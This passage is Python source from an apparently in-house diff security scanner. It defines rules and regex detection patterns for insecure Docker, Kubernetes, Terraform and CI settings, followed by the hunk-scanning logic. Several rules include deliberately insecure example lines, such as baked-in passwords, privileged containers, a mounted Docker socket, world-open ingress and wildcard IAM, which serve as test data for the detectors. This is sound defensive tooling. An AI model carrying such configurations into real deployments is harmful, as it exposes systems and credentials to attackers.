        "`secrets: inherit` hands the called workflow all repository and organization secrets, so a change or compromise there can read any of them.",
        "Pass only the secrets the called workflow uses: `secrets: { NPM_TOKEN: ${{ secrets.NPM_TOKEN }} }`.",
        bad=((".github/workflows/release.yml", "    secrets: inherit"),),
        good=((".github/workflows/release.yml", "    secrets:\n      NPM_TOKEN: ${{ secrets.NPM_TOKEN }}"),),
    ),
    # ------------------------------------------------ containers and infra
    Rule(
        "docker-unpinned-base", "Base image not pinned", "minor", "medium", "CWE-1357", "A03:2025 Software Supply Chain Failures", DOCKER,
        _re(r"^\s*FROM\s+(?:--platform=\S+\s+)?(?!scratch\b)(?:[^\s:@]+(?:\s|$)|\S+:latest\b)", re.IGNORECASE),
        "`latest` (or no tag) means each build can pull a different image, including a compromised one, and builds aren't reproducible.",
        "Pin a version and ideally a digest: `FROM python:3.12-slim@sha256:...`.",
        unless=_re(r"@sha256:"),
        bad=(("Dockerfile", "FROM node:latest"), ("Dockerfile", "FROM ubuntu")),
        good=(("Dockerfile", "FROM python:3.12-slim"),),
    ),
    Rule(
        "docker-secrets-in-image", "Secret baked into the image", "major", "medium", "CWE-538", "A02:2025 Security Misconfiguration", DOCKER,
        _re(r"^\s*(?:ENV|ARG)\s+\w*(?:PASSWORD|PASSWD|SECRET|TOKEN|API_KEY|PRIVATE_KEY|ACCESS_KEY)\w*(?:\s*=\s*|\s+)\S+", re.IGNORECASE),
        "`ENV` and `ARG` values are stored in the image layers and visible with `docker history` to anyone who can pull the image.",
        "Use build secrets (`RUN --mount=type=secret,...`) and runtime environment variables.",
        bad=(("Dockerfile", "ENV DB_PASSWORD=hunter2hunter2"),),
        good=(("Dockerfile", "ENV APP_PORT=8080"),),
    ),
    Rule(
        "docker-remote-add", "ADD from a URL", "minor", "high", "CWE-494", "A03:2025 Software Supply Chain Failures", DOCKER,
        _re(r"^\s*ADD\s+(?:--\S+\s+)*https?://", re.IGNORECASE),
        "The file isn't checked against a hash, so a changed or hijacked download goes straight into the image.",
        "Use `ADD --checksum=sha256:...` or download with `curl` and verify the hash.",
        unless=_re(r"--checksum="),
        bad=(("Dockerfile", "ADD https://example.com/tool.tgz /opt/"),),
        good=(("Dockerfile", "ADD --checksum=sha256:abc https://example.com/tool.tgz /opt/"),),
    ),
    Rule(
        "container-privileged", "Container runs with host-level privileges", "major", "high", "CWE-250", "A02:2025 Security Misconfiguration", K8S + DOCKER + SH,
        _re(r"privileged:\s*true|--privileged\b|hostNetwork:\s*true|hostPID:\s*true|hostIPC:\s*true|allowPrivilegeEscalation:\s*true|/var/run/docker\.sock|runAsUser:\s*0\b|SYS_ADMIN"),
        "A process that breaks out of the app (or an attacker who gets a shell in it) controls the whole node: other containers, host files, cloud credentials.",
        "Drop these settings; run as a non-root user with `allowPrivilegeEscalation: false` and only the capabilities needed.",
        # CI, dev-container and end-to-end setups mount the Docker socket on purpose.
        exclude_files=WORKFLOWS + ("**/ci/**", "**/.devcontainer/**", "**/*devcontainer*", "**/*e2e*/**", "**/*e2e*"),
        yaml_file_has=_re(r"(?m)^\s*(?:-\s*)?(?:image|containers|services|securityContext|volumes|kind):"),
        bad=(("deploy.yaml", "          privileged: true"), ("compose.yml", "      - /var/run/docker.sock:/var/run/docker.sock")),
        good=(("deploy.yaml", "          allowPrivilegeEscalation: false"),),
    ),
    Rule(
        "iac-public-exposure", "Cloud resource open to the internet", "major", "medium", "CWE-284", "A02:2025 Security Misconfiguration", TF + K8S,
        _re(r"cidr_blocks\s*=\s*\[[^\]]*\"0\.0\.0\.0/0\"|ipv6_cidr_blocks\s*=\s*\[[^\]]*\"::/0\"|CidrIp:\s*['\"]?0\.0\.0\.0/0|acl\s*=\s*\"public-read(?:-write)?\"|publicly_accessible\s*=\s*true|block_public_(?:acls|policy)\s*=\s*false|restrict_public_buckets\s*=\s*false"),
        "Internet scanners (Shodan, masscan) find open databases, SSH and admin ports within minutes; public buckets are a top cause of data leaks.",
        "Limit ingress to known ranges or a load balancer, keep buckets private with public access blocks on.",
        bad=(("main.tf", "    cidr_blocks = [\"0.0.0.0/0\"]"), ("main.tf", "  acl = \"public-read\"")),
        good=(("main.tf", "    cidr_blocks = [\"10.0.0.0/8\"]"),),
    ),
    Rule(
        "iac-wildcard-iam", "IAM policy allows everything", "major", "medium", "CWE-732", "A01:2025 Broken Access Control", TF + K8S + ("*.json",),
        _re(r"\"Action\"\s*:\s*\"\*\"|actions\s*=\s*\[\s*\"\*\"\s*\]|\"Principal\"\s*:\s*(?:\"\*\"|\{\s*\"AWS\"\s*:\s*\"\*\")|Action:\s*['\"]?\*['\"]?\s*$|verbs:\s*\[\s*['\"]?\*"),
        "A wildcard grants every permission (or lets anyone assume the role); one leaked credential then owns the account.",
        "List the specific actions and principals needed.",
        bad=(("policy.json", "      \"Action\": \"*\","), ("main.tf", "    actions = [\"*\"]")),
        good=(("policy.json", "      \"Action\": \"s3:GetObject\","),),
    ),
    Rule(
        "iac-encryption-off", "Storage encryption turned off", "minor", "high", "CWE-311", "A04:2025 Cryptographic Failures", TF,
        _re(r"(?:storage_)?encrypted\s*=\s*false|enable_encryption\s*=\s*false|kms_key_id\s*=\s*\"\""),
        "Snapshots, backups and disks are readable by anyone who gets a copy.",
        "Turn encryption on (it's free for most services) and use a KMS key you control.",
        bad=(("main.tf", "  storage_encrypted = false"),),
        good=(("main.tf", "  storage_encrypted = true"),),
    ),
]

# Rules that live in YAML rule packs (security/rule_packs/*.yaml), such as the
# ones `sam evolve` drafts from new advisories. Loaded after the built-in list.
from .packs import bundled_rules  # (needs Rule, defined above)

RULES.extend(bundled_rules(RULES))
RULES_BY_ID = {r.id: r for r in RULES}
MAX_HITS_PER_RULE_PER_FILE = 3

_KEY_RE = re.compile(r"^(\s*)(?:-\s+)?([\w.-]+)\s*:")


def _indent(text: str) -> int:
    return len(text) - len(text.lstrip(" "))


def yaml_block_key(visible: list[str], idx: int) -> str | None:
    """Name of the YAML key whose block contains visible[idx], if the hunk shows it.

    `visible` is the hunk's new-side text (context and added lines).
    A line that is itself `run: ...` belongs to `run`.
    """
    line = visible[idx]
    m = _KEY_RE.match(line)
    if m:
        return m.group(2)
    own = _indent(line)
    for j in range(idx - 1, -1, -1):
        text = visible[j]
        if not text.strip():
            continue
        km = _KEY_RE.match(text)
        if km and _indent(text) < own:
            return km.group(2)
        if _indent(text) < own and not km:
            continue
    return None


# A line ending in a comment with one of these markers is skipped, like Bandit's `# nosec`.
SUPPRESS_RE = re.compile(r"(?:#|//|--|/\*|<!--)\s*(?:nosec|sam-ignore|sam:\s*ignore)\b", re.IGNORECASE)


def is_test_path(path: str) -> bool:
    return bool(TEST_PATH_RE.search(path))


def _scan_hunk(fp: FilePatch, hunk: Hunk, rules: list[Rule], counts: dict[str, int], test: bool) -> list[Hit]:
    hits: list[Hit] = []
    visible = [ln for ln in hunk.lines if ln.kind != "-"]
    texts = [ln.text for ln in visible]
    for i, ln in enumerate(visible):
        if ln.kind != "+" or not ln.new_no:
            continue
        text = ln.text
        if len(text) > 2000 or COMMENT_RE.match(text) or SUPPRESS_RE.search(text):
            continue
        for rule in rules:
            if test and not rule.in_tests:
                continue
            if counts.get(rule.id, 0) >= MAX_HITS_PER_RULE_PER_FILE:
                continue
            if not rule.matches(text):
                continue
            if rule.near_unless and rule.near_unless.search("\n".join(texts[max(0, i - 12):i] + texts[i + 1:i + 3])):
                continue
            if rule.yaml_blocks:
                key = yaml_block_key(texts, i)
                if key not in rule.yaml_blocks:
                    continue
            counts[rule.id] = counts.get(rule.id, 0) + 1
            hits.append(Hit(rule, fp.path, ln.new_no, text.strip()[:300]))
    return hits


def scan_patch(fp: FilePatch, rules: list[Rule] | None = None) -> list[Hit]:
    if fp.binary or fp.patch_missing or fp.status == "removed":
        return []
    name = fp.path.rsplit("/", 1)[-1]
    if any(glob_match(p, name) for p in DOC_FILES):
        return []
    active = [r for r in (rules or RULES) if r.applies_to(fp.path)]
    if fp.full_text is not None and name.lower().endswith((".yaml", ".yml")):
        active = [r for r in active if r.yaml_file_has is None or r.yaml_file_has.search(fp.full_text)]
    if not active:
        return []
    test = is_test_path(fp.path)
    counts: dict[str, int] = {}
    hits: list[Hit] = []
    for hunk in fp.hunks:
        hits.extend(_scan_hunk(fp, hunk, active, counts, test))
    hits.extend(_workflow_context(fp, hits))
    return hits


def _workflow_context(fp: FilePatch, hits: list[Hit]) -> list[Hit]:
    """Raise a PR-head checkout to critical when the same file uses a privileged trigger."""
    if not any(glob_match(p, fp.path) for p in WORKFLOWS):
        return []
    visible = " ".join(ln.text for h in fp.hunks for ln in h.lines if ln.kind != "-")
    if not re.search(r"\b(?:pull_request_target|workflow_run)\b", visible):
        return []
    for h in hits:
        if h.rule.id == "gha-checkout-pr-head":
            h.extra_severity = "critical"
            h.note = "This file uses a privileged trigger, so this is a pwn request."
    return []


def scan_files(files: list[FilePatch], rules: list[Rule] | None = None) -> list[Hit]:
    out: list[Hit] = []
    for fp in files:
        out.extend(scan_patch(fp, rules))
    return out


def all_rules() -> list[Rule]:
    return list(RULES)


@dataclass
class RuleSet:
    """The rules active for a repository after `security.disabled_rules`."""

    rules: list[Rule] = field(default_factory=lambda: list(RULES))

    @classmethod
    def from_disabled(cls, disabled: list[str]) -> "RuleSet":
        skip = set(disabled)
        return cls([r for r in RULES if r.id not in skip])
